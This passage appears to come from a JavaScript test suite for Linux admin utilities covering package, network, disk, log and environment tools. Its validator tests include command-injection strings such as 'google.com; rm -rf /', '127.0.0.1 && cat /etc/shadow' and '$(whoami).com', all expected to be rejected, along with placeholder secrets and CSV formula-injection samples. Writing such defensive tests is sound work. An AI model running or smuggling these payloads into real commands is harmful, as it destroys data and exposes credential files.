  assert.equal(sortedByNameAsc[2].name, 'nginx');

  const sortedBySizeDesc = packageUtils.sortPackages(testInventory, 'size', 'desc');
  assert.equal(sortedBySizeDesc[0].name, 'git'); // 15.1 MB
  assert.equal(sortedBySizeDesc[1].name, 'nginx'); // 2.4 MB
  assert.equal(sortedBySizeDesc[2].name, 'libssl3'); // 1.2 MB

  const sortedByStatus = packageUtils.sortPackages(testInventory, 'status', 'asc');
  assert.equal(sortedByStatus[0].name, 'libssl3'); // Security upgrade prioritized
  assert.equal(sortedByStatus[1].name, 'nginx'); // Regular upgrade
  assert.equal(sortedByStatus[2].name, 'git'); // Installed

  // 11. Cross-Distro Command Builders (apt, dnf, pacman, zypper, apk)
  assert.match(packageUtils.buildInstallCommand('apt', 'nginx'), /apt-get install -y 'nginx'/);
  assert.match(packageUtils.buildInstallCommand('dnf', 'nginx'), /dnf install -y 'nginx'/);
  assert.match(packageUtils.buildInstallCommand('pacman', 'nginx'), /pacman -S --noconfirm 'nginx'/);
  assert.match(packageUtils.buildInstallCommand('zypper', 'nginx'), /zypper --non-interactive in 'nginx'/);
  assert.match(packageUtils.buildInstallCommand('apk', 'nginx'), /apk add --no-cache 'nginx'/);

  assert.match(packageUtils.buildUpgradeCommand('apt', 'all'), /apt-get update && DEBIAN_FRONTEND=noninteractive apt-get upgrade -y/);
  assert.match(packageUtils.buildUpgradeCommand('dnf', 'all'), /dnf upgrade -y/);
  assert.match(packageUtils.buildUpgradeCommand('pacman', 'all'), /pacman -Syu --noconfirm/);
  assert.match(packageUtils.buildUpgradeCommand('apk', 'all'), /apk upgrade --update/);

  assert.match(packageUtils.buildUpgradeCommand('apt', 'nginx'), /apt-get install --only-upgrade -y 'nginx'/);
  assert.match(packageUtils.buildUpgradeCommand('dnf', 'nginx'), /dnf upgrade -y 'nginx'/);

  assert.match(packageUtils.buildUninstallCommand('apt', 'nginx', true), /apt-get purge -y 'nginx'/);
  assert.match(packageUtils.buildUninstallCommand('dnf', 'nginx'), /dnf remove -y 'nginx'/);
  assert.match(packageUtils.buildUninstallCommand('pacman', 'nginx'), /pacman -Rns --noconfirm 'nginx'/);

  // 12. Package Hold / Version Pinning
  assert.match(packageUtils.buildHoldCommand('apt', 'postgresql'), /apt-mark hold 'postgresql'/);
  assert.match(packageUtils.buildUnholdCommand('apt', 'postgresql'), /apt-mark unhold 'postgresql'/);
  assert.match(packageUtils.buildHoldCommand('dnf', 'postgresql'), /dnf versionlock add 'postgresql'/);
  assert.match(packageUtils.buildUnholdCommand('dnf', 'postgresql'), /dnf versionlock delete 'postgresql'/);
  assert.match(packageUtils.buildListHeldCommand('apt'), /apt-mark showhold/);
  assert.match(packageUtils.buildListHeldCommand('dnf'), /dnf versionlock list/);

  // 13. CSV Formula Injection Defense & Exporters
  assert.equal(packageUtils.sanitizeCsvCell('=1+1'), `"'=1+1"`);
  assert.equal(packageUtils.sanitizeCsvCell('+cmd'), ` "'+cmd"`.trim());
  assert.equal(packageUtils.sanitizeCsvCell('-5'), `"'-5"`);
  assert.equal(packageUtils.sanitizeCsvCell('@SUM(A1)'), `"'@SUM(A1)"`);
  assert.equal(packageUtils.sanitizeCsvCell('normal-pkg'), `"normal-pkg"`);

  const csvExport = packageUtils.exportPackagesToCsv(testInventory, 'bastion-host');
  assert.match(csvExport, /Package Name,Installed Version,Architecture,Size,Status/);
  assert.match(csvExport, /"nginx","1.24.0"/);
  assert.match(csvExport, /"SECURITY_UPGRADE"/);

  const mdExport = packageUtils.exportPackagesToMarkdown(testInventory, 'bastion-host', 'apt');
  assert.match(mdExport, /# Linux Package Inventory Report/);
  assert.match(mdExport, /Total Packages/);
  assert.match(mdExport, /\| Package Name \| Version \| Arch \| Size \| Status \| Description \|/);
  assert.match(mdExport, /`nginx`/);
});

test('Network Manager utility suite: host/port validation, route parsing, traceroute generator, socket leak detection, and inventory export', async () => {
  // 1. validateHostOrDomain
  assert.equal(networkUtils.validateHostOrDomain('google.com').valid, true);
  assert.equal(networkUtils.validateHostOrDomain('sub.domain.co.uk').valid, true);
  assert.equal(networkUtils.validateHostOrDomain('192.168.1.1').valid, true);
  assert.equal(networkUtils.validateHostOrDomain('10.0.0.1').valid, true);
  assert.equal(networkUtils.validateHostOrDomain('2001:db8::1').valid, true);
  assert.equal(networkUtils.validateHostOrDomain('').valid, false);
  assert.equal(networkUtils.validateHostOrDomain('   ').valid, false);
  assert.equal(networkUtils.validateHostOrDomain('a'.repeat(256)).valid, false);
  assert.equal(networkUtils.validateHostOrDomain('google.com; rm -rf /').valid, false);
  assert.equal(networkUtils.validateHostOrDomain('127.0.0.1 && cat /etc/shadow').valid, false);
  assert.equal(networkUtils.validateHostOrDomain('host`id`').valid, false);
  assert.equal(networkUtils.validateHostOrDomain('$(whoami).com').valid, false);

  // 2. validatePortNumber
  assert.equal(networkUtils.validatePortNumber(80).valid, true);
  assert.equal(networkUtils.validatePortNumber(443).valid, true);
  assert.equal(networkUtils.validatePortNumber('8080').valid, true);
  assert.equal(networkUtils.validatePortNumber(65535).valid, true);
  assert.equal(networkUtils.validatePortNumber(0).valid, false);
  assert.equal(networkUtils.validatePortNumber(-1).valid, false);
  assert.equal(networkUtils.validatePortNumber(65536).valid, false);
  assert.equal(networkUtils.validatePortNumber('abc').valid, false);

  // 3. evaluatePortKillRisk
  // Active SSH session match on port 22
  const sshRisk22 = networkUtils.evaluatePortKillRisk(22, 'tcp', 22);
  assert.equal(sshRisk22.atRisk, true);
  assert.equal(sshRisk22.isSsh, true);
  assert.match(sshRisk22.warning, /active SSH remote session/i);

  // Active SSH session match on custom port 2222
  const sshRiskCustom = networkUtils.evaluatePortKillRisk(2222, 'tcp', 2222);
  assert.equal(sshRiskCustom.atRisk, true);
  assert.equal(sshRiskCustom.isSsh, true);

  // Port 53 (DNS)
  const dnsRisk = networkUtils.evaluatePortKillRisk(53, 'udp', 22);
  assert.equal(dnsRisk.atRisk, true);
  assert.equal(dnsRisk.isSsh, false);
  assert.match(dnsRisk.warning, /DNS name resolution/i);

  // Port 67 (DHCP)
  const dhcpRisk = networkUtils.evaluatePortKillRisk(67, 'udp', 22);
  assert.equal(dhcpRisk.atRisk, true);
  assert.equal(dhcpRisk.isSsh, false);
  assert.match(dhcpRisk.warning, /DHCP/i);

  // Standard application port (safe)
  const appPortRisk = networkUtils.evaluatePortKillRisk(3000, 'tcp', 22);
  assert.equal(appPortRisk.atRisk, false);
  assert.equal(appPortRisk.isSsh, false);

  // 4. parseRouteTable
  const sampleRouteOutput = [
    'default via 192.168.1.1 dev eth0 proto dhcp metric 100',
    '10.244.0.0/16 dev cbr0 proto kernel scope link src 10.244.0.1',
    '192.168.1.0/24 dev eth0 proto kernel scope link src 192.168.1.105 metric 100'
  ].join('\n');
  const parsedRoutes = networkUtils.parseRouteTable(sampleRouteOutput);
  assert.equal(parsedRoutes.length, 3);
  assert.equal(parsedRoutes[0].destination, '0.0.0.0/0 (Default)');
  assert.equal(parsedRoutes[0].gateway, '192.168.1.1');
  assert.equal(parsedRoutes[0].iface, 'eth0');
  assert.equal(parsedRoutes[0].metric, 100);
  assert.equal(parsedRoutes[0].isDefault, true);

  assert.equal(parsedRoutes[1].destination, '10.244.0.0/16');
  assert.equal(parsedRoutes[1].gateway, '*');
  assert.equal(parsedRoutes[1].iface, 'cbr0');
  assert.equal(parsedRoutes[1].isDefault, false);

  // 5. buildTracerouteCommand
  const traceCmd = networkUtils.buildTracerouteCommand('1.1.1.1', 15);
  assert.match(traceCmd, /traceroute -n -m 15 -w 2 -- '1.1.1.1'/);
  assert.match(traceCmd, /tracepath -n -m 15 -- '1.1.1.1'/);

  // Shell quote escaping
  const traceEscaped = networkUtils.buildTracerouteCommand("test'target.com", 20);
  assert.match(traceEscaped, /'test'\\''target.com'/);

  // 6. computeSocketSummary
  const sampleConns = [
    { protocol: 'TCP', local: '0.0.0.0:80', remote: '0.0.0.0:*', state: 'LISTEN', pid: 100 },
    { protocol: 'TCP', local: '192.168.1.10:80', remote: '10.0.0.5:54321', state: 'ESTABLISHED', pid: 100 },
    { protocol: 'TCP', local: '192.168.1.10:80', remote: '10.0.0.6:54322', state: 'ESTABLISHED', pid: 100 },
    { protocol: 'TCP', local: '192.168.1.10:80', remote: '10.0.0.7:54323', state: 'TIME_WAIT', pid: 0 },
  ];
  const summary = networkUtils.computeSocketSummary(sampleConns);
  assert.equal(summary.total, 4);
  assert.equal(summary.listen, 1);
  assert.equal(summary.established, 2);
  assert.equal(summary.timeWait, 1);
  assert.equal(summary.closeWait, 0);
  assert.equal(summary.hasLeaks, false);

  // Leaks detection when close_wait > 50
  const leakingConns = Array.from({ length: 60 }, (_, i) => ({
    protocol: 'TCP', local: `127.0.0.1:8080`, remote: `127.0.0.1:${20000 + i}`, state: 'CLOSE_WAIT', pid: 500
  }));
  const leakSummary = networkUtils.computeSocketSummary(leakingConns);
  assert.equal(leakSummary.hasLeaks, true);
  assert.match(leakSummary.leakWarning, /High CLOSE_WAIT socket count/i);

  // 7. exportNetworkInventoryToJson & exportSocketsToCsv
  const sampleInterfaces = [
    { name: 'eth0', ipv4: '192.168.1.105/24', ipv6: 'fe80::1', mac: '52:54:00:12:34:56', state: 'UP', mtu: 1500, rx: '1.2 GB', tx: '850 MB' }
  ];
  const samplePorts = [
    { protocol: 'TCP', port: 80, bindAddr: '0.0.0.0', process: 'nginx', pid: 1420 },
    { protocol: 'TCP', port: 22, bindAddr: '0.0.0.0', process: 'sshd', pid: 850 }
  ];
  const jsonExport = networkUtils.exportNetworkInventoryToJson(
    'prod-server-01',
    sampleInterfaces,
    samplePorts,
    sampleConns,
    parsedRoutes
  );
  const parsedJson = JSON.parse(jsonExport);
  assert.equal(parsedJson.host, 'prod-server-01');
  assert.equal(parsedJson.summary.interfaceCount, 1);
  assert.equal(parsedJson.summary.listeningPortCount, 2);
  assert.equal(parsedJson.summary.activeConnectionCount, 4);
  assert.equal(parsedJson.summary.routeCount, 3);
  assert.equal(parsedJson.listeningPorts[0].port, 80);

  const csvExport = networkUtils.exportSocketsToCsv(samplePorts);
  assert.match(csvExport, /^Protocol,Port,Bind Address,Process,PID/m);
  assert.match(csvExport, /TCP,80,0.0.0.0,"nginx",1420/);
  assert.match(csvExport, /TCP,22,0.0.0.0,"sshd",850/);
});

test('Disk Utility suite: device/mount validation, SATA/NVMe SMART parsing, inode tracking, first aid script, and inventory export', async () => {
  // 1. validateDevicePath
  assert.equal(diskUtils.validateDevicePath('/dev/sda').valid, true);
  assert.equal(diskUtils.validateDevicePath('/dev/sda1').valid, true);
  assert.equal(diskUtils.validateDevicePath('/dev/nvme0n1').valid, true);
  assert.equal(diskUtils.validateDevicePath('/dev/nvme0n1p2').valid, true);
  assert.equal(diskUtils.validateDevicePath('/dev/mapper/vg-root').valid, true);
  assert.equal(diskUtils.validateDevicePath('UUID=e87b64f3-1234-5678-9abc-def012345678').valid, true);
  assert.equal(diskUtils.validateDevicePath('LABEL=DATA').valid, true);
  assert.equal(diskUtils.validateDevicePath('').valid, false);
  assert.equal(diskUtils.validateDevicePath('   ').valid, false);
  assert.equal(diskUtils.validateDevicePath('/dev/sda; rm -rf /').valid, false);
  assert.equal(diskUtils.validateDevicePath('/dev/sda && cat /etc/shadow').valid, false);
  assert.equal(diskUtils.validateDevicePath('$(id)').valid, false);

  // 2. validateMountPoint
  assert.equal(diskUtils.validateMountPoint('/').valid, true);
  assert.equal(diskUtils.validateMountPoint('/mnt').valid, true);
  assert.equal(diskUtils.validateMountPoint('/mnt/data').valid, true);
  assert.equal(diskUtils.validateMountPoint('/media/usb0').valid, true);
  assert.equal(diskUtils.validateMountPoint('/var/www').valid, true);
  assert.equal(diskUtils.validateMountPoint('mnt/data').valid, false);
  assert.equal(diskUtils.validateMountPoint('').valid, false);
  assert.equal(diskUtils.validateMountPoint('/proc').valid, false);
  assert.equal(diskUtils.validateMountPoint('/sys').valid, false);
  assert.equal(diskUtils.validateMountPoint('/dev').valid, false);

  // 3. isProtectedSystemMount
  assert.equal(diskUtils.isProtectedSystemMount('/'), true);
  assert.equal(diskUtils.isProtectedSystemMount('/boot'), true);
  assert.equal(diskUtils.isProtectedSystemMount('/boot/efi'), true);
  assert.equal(diskUtils.isProtectedSystemMount('/proc'), true);
  assert.equal(diskUtils.isProtectedSystemMount('/sys'), true);
  assert.equal(diskUtils.isProtectedSystemMount('/mnt/data'), false);
  assert.equal(diskUtils.isProtectedSystemMount('/home/user'), false);

  // 4. parseSmartOutput - SATA Drive
  const sataSmartSample = [
    '=== START OF READ SMART DATA SECTION ===',
    'SMART overall-health self-assessment test result: PASSED',
    'ID# ATTRIBUTE_NAME          FLAG     VALUE WORST THRESH TYPE      UPDATED  WHEN_FAILED RAW_VALUE',
    '  5 Reallocated_Sector_Ct   0x0033   100   100   010    Pre-fail  Always       -       0',
    '  9 Power_On_Hours          0x0032   098   098   000    Old_age   Always       -       8760',
    '194 Temperature_Celsius     0x0022   100   100   000    Old_age   Always       -       32'
  ].join('\n');
  const sataResult = diskUtils.parseSmartOutput(sataSmartSample);
  assert.equal(sataResult.status, 'PASSED');
  assert.equal(sataResult.deviceType, 'SATA');
  assert.equal(sataResult.temperature, '32°C');
  assert.equal(sataResult.powerOnHours, '8760 hrs');
  assert.equal(sataResult.reallocatedSectors, 0);
  assert.equal(sataResult.healthPct, 100);

  // 5. parseSmartOutput - NVMe Drive (Enterprise Cloud Drive)
  const nvmeSmartSample = [
    'SMART/Health Information (NVMe Log 0x02)',
    'Critical Warning:                   0x00',
    'Temperature:                        36 Celsius',
    'Available Spare:                    100%',
    'Available Spare Threshold:          10%',
    'Percentage Used:                    3%',
    'Data Units Read:                    1,234,567 [632 GB]',
    'Data Units Written:                 987,654 [505 GB]',
    'Host Read Commands:                 12,345,678',
    'Host Write Commands:                9,876,543',
    'Power On Hours:                     2,400',
    'Power Cycles:                       45',
    'SMART overall-health self-assessment test result: PASSED'
  ].join('\n');
  const nvmeResult = diskUtils.parseSmartOutput(nvmeSmartSample);
  assert.equal(nvmeResult.status, 'PASSED');
  assert.equal(nvmeResult.deviceType, 'NVMe');
  assert.equal(nvmeResult.temperature, '36°C');
  assert.equal(nvmeResult.powerOnHours, '2400 hrs');
  assert.equal(nvmeResult.wearLevelPct, 3);
  assert.equal(nvmeResult.availableSparePct, 100);
  assert.equal(nvmeResult.healthPct, 100);

  // 6. parseSmartOutput - Failing NVMe Drive with Critical Warning
  const nvmeFailingSample = [
    'SMART/Health Information (NVMe Log 0x02)',
    'Critical Warning:                   0x05',
    'Temperature:                        68 Celsius',
    'Available Spare:                    15%',
    'Percentage Used:                    92%',
    'Power On Hours:                     35,000',
    'SMART overall-health self-assessment test result: FAILED'
  ].join('\n');
  const nvmeFailingResult = diskUtils.parseSmartOutput(nvmeFailingSample);
  assert.equal(nvmeFailingResult.status, 'FAILED');
  assert.match(nvmeFailingResult.criticalWarning, /Critical hardware alert flag active/);
  assert.equal(nvmeFailingResult.healthPct <= 40, true);

  // 7. parseInodeUsage
  const sampleDfInode = [
    'Filesystem       Inodes   IUsed   IFree IUse% Mounted on',
    '/dev/sda1       1310720 1250000   60720   96% /',
    '/dev/sda2       2621440  200000 2421440    8% /data'
  ].join('\n');
  const parsedInodes = diskUtils.parseInodeUsage(sampleDfInode);
  assert.equal(parsedInodes.length, 2);
  assert.equal(parsedInodes[0].mountPoint, '/');
  assert.equal(parsedInodes[0].inodesPercent, 96);
  assert.equal(parsedInodes[0].isExhausted, true);
  assert.match(parsedInodes[0].warning, /CRITICAL: Inode usage at 96%/);

  assert.equal(parsedInodes[1].mountPoint, '/data');
  assert.equal(parsedInodes[1].inodesPercent, 8);
  assert.equal(parsedInodes[1].isExhausted, false);

  // 8. buildFirstAidScript
  const faScript = diskUtils.buildFirstAidScript('/dev/sda1', '/');
  assert.match(faScript, /DEV='\/dev\/sda1'/);
  assert.match(faScript, /tune2fs -l/);
  assert.match(faScript, /lsblk --discard/);
  assert.match(faScript, /smartctl -H/);

  // 9. buildDiskBenchmarkCommand & buildFstrimCommand
  const bmCmd = diskUtils.buildDiskBenchmarkCommand('/dev/sda');
  assert.match(bmCmd, /hdparm -tT/);
  assert.match(bmCmd, /dd if="\$DEV" of=\/dev\/null bs=1M count=256 iflag=direct/);

  const trimCmd = diskUtils.buildFstrimCommand('/mnt/data');
  assert.match(trimCmd, /fstrim -v -- '\/mnt\/data'/);

  // 10. exportDiskInventoryToJson & exportPartitionsToCsv
  const sampleDevs = [
    { name: 'sda', path: '/dev/sda', size: '500 GB', typeName: 'disk', isSystem: true },
    { name: 'sda1', path: '/dev/sda1', size: '100 GB', typeName: 'part', fstype: 'ext4', mountpoint: '/', isSystem: true }
  ];
  const sampleMounts = [
    { mount: '/', fs: '/dev/sda1', size: '100 GB', used: '40 GB', avail: '60 GB', percent: 40 }
  ];
  const jsonInv = diskUtils.exportDiskInventoryToJson('web-bastion-01', sampleDevs, sampleMounts, [], parsedInodes);
  const parsedJson = JSON.parse(jsonInv);
  assert.equal(parsedJson.host, 'web-bastion-01');
  assert.equal(parsedJson.summary.physicalDiskCount, 1);
  assert.equal(parsedJson.summary.partitionCount, 1);
  assert.equal(parsedJson.inodeUsage.length, 2);

  const csvParts = diskUtils.exportPartitionsToCsv(sampleDevs);
  assert.match(csvParts, /^Name,Device Path,Size,Type,Filesystem,Mount Point,UUID,OS System/m);
  assert.match(csvParts, /sda,\/dev\/sda,500 GB,disk,,,,YES/);
  assert.match(csvParts, /sda1,\/dev\/sda1,100 GB,part,ext4,\/,,YES/);
});

test('Console Log Studio utility suite: syslog/ISO/JSON/Nginx parsing, word-boundary triage, regex filtering, telemetry, and SIEM export', async () => {
  // 1. validateLogFilePath
  assert.equal(logsUtils.validateLogFilePath('/var/log/syslog').valid, true);
  assert.equal(logsUtils.validateLogFilePath('/var/log/nginx/access.log').valid, true);
  assert.equal(logsUtils.validateLogFilePath('/var/log/auth.log').valid, true);
  assert.equal(logsUtils.validateLogFilePath('/var/log/redis/redis-server.log').valid, true);
  assert.equal(logsUtils.validateLogFilePath('').valid, false);
  assert.equal(logsUtils.validateLogFilePath('   ').valid, false);
  assert.equal(logsUtils.validateLogFilePath('var/log/relative.log').valid, false);
  assert.equal(logsUtils.validateLogFilePath('/var/log/file; rm -rf /').valid, false);
  assert.equal(logsUtils.validateLogFilePath('/var/log/file$(id)').valid, false);
  assert.equal(logsUtils.validateLogFilePath('/var/log/file\0null').valid, false);
  assert.equal(logsUtils.validateLogFilePath('/dev/sda').valid, false);

  // 2. detectLogSeverity - Word boundary & false positive prevention
  // Substrings like 'err' inside 'referral', 'carrier', 'terry', 'interrupted' must NOT trigger error
  assert.equal(logsUtils.detectLogSeverity('referral link accepted for user terry'), 'info');
  assert.equal(logsUtils.detectLogSeverity('call interrupted by carrier'), 'info');
  assert.equal(logsUtils.detectLogSeverity('warning: disk usage at 85%'), 'warn');
  assert.equal(logsUtils.detectLogSeverity('[WARN] connection retry attempt 2'), 'warn');
  assert.equal(logsUtils.detectLogSeverity('database connection failed to connect: connection refused'), 'error');
  assert.equal(logsUtils.detectLogSeverity('kernel: segfault at 00000000 ip 00007f'), 'error');
  assert.equal(logsUtils.detectLogSeverity('[ERROR] out of memory killed process 42'), 'error');
  assert.equal(logsUtils.detectLogSeverity('{"level":"error","msg":"disk full"}'), 'error');
  assert.equal(logsUtils.detectLogSeverity('{"level":"warn","msg":"deprecated parameter"}'), 'warn');
  assert.equal(logsUtils.detectLogSeverity('[DEBUG] query executed in 2ms'), 'debug');
  assert.equal(logsUtils.detectLogSeverity('HTTP request processed', 502), 'error');
  assert.equal(logsUtils.detectLogSeverity('HTTP request processed', 404), 'warn');
  assert.equal(logsUtils.detectLogSeverity('HTTP request processed', 200), 'info');

  // 3. parseLogLine - RFC 3164 Syslog format
  const syslogLine = 'Nov 17 06:45:12 bastion sshd[1234]: Accepted publickey for admin from 192.168.1.5 port 52342 ssh2';
  const parsedSyslog = logsUtils.parseLogLine(syslogLine, 0);
  assert.equal(parsedSyslog.timestamp, 'Nov 17 06:45:12');
  assert.equal(parsedSyslog.subsystem, 'sshd');
  assert.equal(parsedSyslog.pid, '1234');
  assert.equal(parsedSyslog.level, 'info');
  assert.match(parsedSyslog.message, /Accepted publickey for admin/);

  // 4. parseLogLine - RFC 5424 ISO format
  const isoLine = '2026-11-17T06:45:12.123+00:00 bastion kernel: [1234.56] usb 1-1: USB disconnect';
  const parsedIso = logsUtils.parseLogLine(isoLine, 1);
  assert.equal(parsedIso.timestamp, '2026-11-17 06:45:12.123');
  assert.equal(parsedIso.subsystem, 'kernel');
  assert.equal(parsedIso.level, 'info');

  // 5. parseLogLine - Nginx Combined Access Log (200 OK vs 500 Error)
  const nginxOkLine = '192.168.1.50 - - [17/Nov/2026:10:00:00 +0000] "GET /api/v1/metrics HTTP/1.1" 200 4523';
  const parsedNginxOk = logsUtils.parseLogLine(nginxOkLine, 2);
  assert.equal(parsedNginxOk.subsystem, 'nginx-access');
  assert.equal(parsedNginxOk.level, 'info');
  assert.equal(parsedNginxOk.httpStatus, 200);
  assert.equal(parsedNginxOk.httpMethod, 'GET');

  const nginxErrLine = '192.168.1.50 - - [17/Nov/2026:10:00:01 +0000] "POST /api/v1/checkout HTTP/1.1" 500 128';
  const parsedNginxErr = logsUtils.parseLogLine(nginxErrLine, 3);
  assert.equal(parsedNginxErr.subsystem, 'nginx-access');
  assert.equal(parsedNginxErr.level, 'error');
  assert.equal(parsedNginxErr.httpStatus, 500);

  // 6. parseLogLine - Structured JSON Log
  const jsonLine = JSON.stringify({
    timestamp: '2026-11-17 10:05:00',
    level: 'error',
    message: 'PostgreSQL connection pool exhausted',
    subsystem: 'pg_pool',
    pid: 9876
  });
  const parsedJsonLog = logsUtils.parseLogLine(jsonLine, 4);
  assert.equal(parsedJsonLog.level, 'error');
  assert.equal(parsedJsonLog.subsystem, 'pg_pool');
  assert.equal(parsedJsonLog.pid, '9876');
  assert.equal(parsedJsonLog.message, 'PostgreSQL connection pool exhausted');

  // 7. Deterministic Line ID Generation (preserving selection across polling)
  const idA = logsUtils.computeLineId('10:00:00', 'sshd', 'Accepted key', 5);
  const idB = logsUtils.computeLineId('10:00:00', 'sshd', 'Accepted key', 5);
  const idC = logsUtils.computeLineId('10:00:01', 'sshd', 'Accepted key', 5);
  assert.equal(idA, idB, 'Deterministic IDs for identical lines must match');
  assert.notEqual(idA, idC, 'Different timestamps must generate distinct IDs');

  // 8. filterLogEntries - Level, regex, subsystem, and exclude filters
  const sampleEntries = [
    parsedSyslog,
    parsedIso,
    parsedNginxOk,
    parsedNginxErr,
    parsedJsonLog
  ];

  // Level filter
  const errorsOnly = logsUtils.filterLogEntries(sampleEntries, { level: 'error' });
  assert.equal(errorsOnly.length, 2); // nginx 500 + json pg_pool

  // Subsystem filter
  const sshdOnly = logsUtils.filterLogEntries(sampleEntries, { subsystem: 'sshd' });
  assert.equal(sshdOnly.length, 1);
  assert.equal(sshdOnly[0].subsystem, 'sshd');

  // RegEx search filter
  const regexMatch = logsUtils.filterLogEntries(sampleEntries, { search: 'HTTP\\s+500|checkout', isRegex: true });
  assert.equal(regexMatch.length, 1);
  assert.equal(regexMatch[0].httpStatus, 500);

  // Exclude filter
  const withoutNginx = logsUtils.filterLogEntries(sampleEntries, { exclude: 'nginx-access' });
  assert.equal(withoutNginx.length, 3);

  // 9. computeLogTelemetry - Metrics, top failures & anomaly spike
  const telemetry = logsUtils.computeLogTelemetry(sampleEntries);
  assert.equal(telemetry.total, 5);
  assert.equal(telemetry.errorCount, 2);
  assert.equal(telemetry.infoCount, 3);
  assert.equal(telemetry.errorPercentage, 40);
  assert.equal(telemetry.topErrorSubsystems.length, 2);
  assert.equal(telemetry.topErrorSubsystems[0].count, 1);

  // 10. Command Builders (journalctl, dmesg, tail)
  const jCmd = logsUtils.buildJournalCommand({
    unit: 'nginx.service',
    priority: 'err',
    since: '1 hour ago',
    lines: 250,
    boot: true
  });
  assert.match(jCmd, /journalctl --no-pager/);
  assert.match(jCmd, /-n 250/);
  assert.match(jCmd, /-b/);
  assert.match(jCmd, /-u 'nginx\.service'/);
  assert.match(jCmd, /-p 'err'/);
  assert.match(jCmd, /--since '1 hour ago'/);

  const dmesgCmd = logsUtils.buildDmesgCommand(300);
  assert.match(dmesgCmd, /dmesg -T/);
  assert.match(dmesgCmd, /journalctl -k -n 300/);

  const tailCmd = logsUtils.buildTailLogCommand('/var/log/redis/redis-server.log', 150);
  assert.match(tailCmd, /tail -n 150 -- '\/var\/log\/redis\/redis-server\.log'/);

  // 11. SIEM JSON, CSV, and Plaintext Export
  const jsonExport = logsUtils.exportLogsToJson('prod-bastion-01', sampleEntries, true);
  const parsedExport = JSON.parse(jsonExport);
  assert.equal(parsedExport.host, 'prod-bastion-01');
  assert.equal(parsedExport.summary.total, 5);
  assert.equal(parsedExport.entries.length, 5);

  const csvExport = logsUtils.exportLogsToCsv(sampleEntries, true);
  assert.match(csvExport, /^ID,Timestamp,Level,Subsystem,PID,Message/m);
  assert.match(csvExport, /"sshd","1234"/);

  const logExport = logsUtils.exportLogsToPlaintext(sampleEntries, true);
  assert.match(logExport, /\[Nov 17 06:45:12\] \[INFO\] sshd\[1234\]: Accepted publickey/);
});

test('Environment Studio utility suite: POSIX identifier validation, path anomaly detection, secret sniffing, drift detection, and DevOps exports', async () => {
  // 1. validateEnvKey - POSIX identifiers & reserved keywords
  assert.equal(envUtils.validateEnvKey('PATH').valid, true);
  assert.equal(envUtils.validateEnvKey('JAVA_HOME').valid, true);
  assert.equal(envUtils.validateEnvKey('_PRIVATE_VAR').valid, true);
  assert.equal(envUtils.validateEnvKey('APP_PORT_8080').valid, true);
  assert.equal(envUtils.validateEnvKey('').valid, false);
  assert.equal(envUtils.validateEnvKey('   ').valid, false);
  assert.equal(envUtils.validateEnvKey('123_VAR').valid, false); // cannot start with digit
  assert.equal(envUtils.validateEnvKey('MY-VAR').valid, false); // hyphens not allowed in shell vars
  assert.equal(envUtils.validateEnvKey('KEY;rm').valid, false); // command injection
  assert.equal(envUtils.validateEnvKey('for').valid, false); // reserved keyword
  assert.equal(envUtils.validateEnvKey('while').valid, false); // reserved keyword
  assert.equal(envUtils.validateEnvKey('if').valid, false); // reserved keyword

  // 2. validateEnvValue - Safety warnings on PATH stripping /bin
  const unsafePath = envUtils.validateEnvValue('PATH', '/opt/custom/bin:/home/user/bin');
  assert.equal(unsafePath.valid, true);
  assert.match(unsafePath.warning, /CRITICAL WARNING: The PATH does not include \/bin or \/usr\/bin/);

  const safePath = envUtils.validateEnvValue('PATH', '/usr/local/bin:/usr/bin:/bin');
  assert.equal(safePath.valid, true);
  assert.equal(safePath.warning, undefined);

  // Reject binary null bytes
  assert.equal(envUtils.validateEnvValue('FOO', 'bar\0baz').valid, false);

  // 3. isSensitiveEnvVariable - Key names and value sniffing
  assert.equal(envUtils.isSensitiveEnvVariable('API_KEY'), true);
  assert.equal(envUtils.isSensitiveEnvVariable('DB_PASSWORD'), true);
  assert.equal(envUtils.isSensitiveEnvVariable('AUTH_TOKEN'), true);
  assert.equal(envUtils.isSensitiveEnvVariable('SESSION_SECRET'), true);
  assert.equal(envUtils.isSensitiveEnvVariable('PORT', '8080'), false);
  assert.equal(envUtils.isSensitiveEnvVariable('NODE_ENV', 'production'), false);

  // Value sniffing: JWT tokens, GitHub tokens, AWS keys, Private keys, DB connection strings
  assert.equal(envUtils.isSensitiveEnvVariable('APP_CONFIG', 'ghp_1234567890abcdefghijklmnopqrstuvwxyz'), true);
  assert.equal(envUtils.isSensitiveEnvVariable('CUSTOM_URI', 'postgres://app_user:s3cr3t_pass@db.internal:5432/main'), true);
  assert.equal(envUtils.isSensitiveEnvVariable('CERT', '-----BEGIN RSA PRIVATE KEY-----\nMIIE...'), true);

  // 4. detectPathAnomalies - Duplicates, relative paths (CWE-426), and empty segments
  const dirtyPaths = ['/usr/local/bin', '/usr/bin', '.', 'bin', '/usr/local/bin', '', '/bin'];
  const anomalies = envUtils.detectPathAnomalies(dirtyPaths);
  assert.equal(anomalies.hasAnomalies, true);
  assert.deepEqual(anomalies.duplicates, ['/usr/local/bin']);
  assert.deepEqual(anomalies.relativePaths, ['.', 'bin']);
  assert.equal(anomalies.emptySegments, true);
  assert.deepEqual(anomalies.cleanedPaths, ['/usr/local/bin', '/usr/bin', '.', 'bin', '/bin']);

  // Clean paths
  const cleanPaths = ['/usr/local/bin', '/usr/bin', '/bin'];
  const cleanReport = envUtils.detectPathAnomalies(cleanPaths);
  assert.equal(cleanReport.hasAnomalies, false);

  // 5. detectEnvDrift - Configuration vs Live Shell session
  assert.equal(envUtils.detectEnvDrift('/usr/bin:/bin', '/usr/bin:/bin'), false);
  assert.equal(envUtils.detectEnvDrift('8080', '9000'), true);
  assert.equal(envUtils.detectEnvDrift(undefined, '8080'), false);

  // 6. parseBatchDotEnv - Batch import parser
  const sampleDotEnv = [
    '# Standard comments',
    'NODE_ENV=production',
    'PORT=3000',
    'export DATABASE_URL="postgres://localhost:5432/mydb"',
    'CACHE_TTL=\'3600\'',
    '',
    'INVALID LINE WITHOUT EQUALS'
  ].join('\n');
  const batchRes = envUtils.parseBatchDotEnv(sampleDotEnv);
  assert.equal(batchRes.entries.length, 4);
  assert.equal(batchRes.entries[0].key, 'NODE_ENV');
  assert.equal(batchRes.entries[0].value, 'production');
  assert.equal(batchRes.entries[1].key, 'PORT');
  assert.equal(batchRes.entries[2].key, 'DATABASE_URL');
  assert.equal(batchRes.entries[2].value, 'postgres://localhost:5432/mydb');
  assert.equal(batchRes.entries[2].isExport, true);
  assert.equal(batchRes.entries[3].value, '3600');
  assert.equal(batchRes.errors.length, 1);
  assert.equal(batchRes.skippedCount, 2);

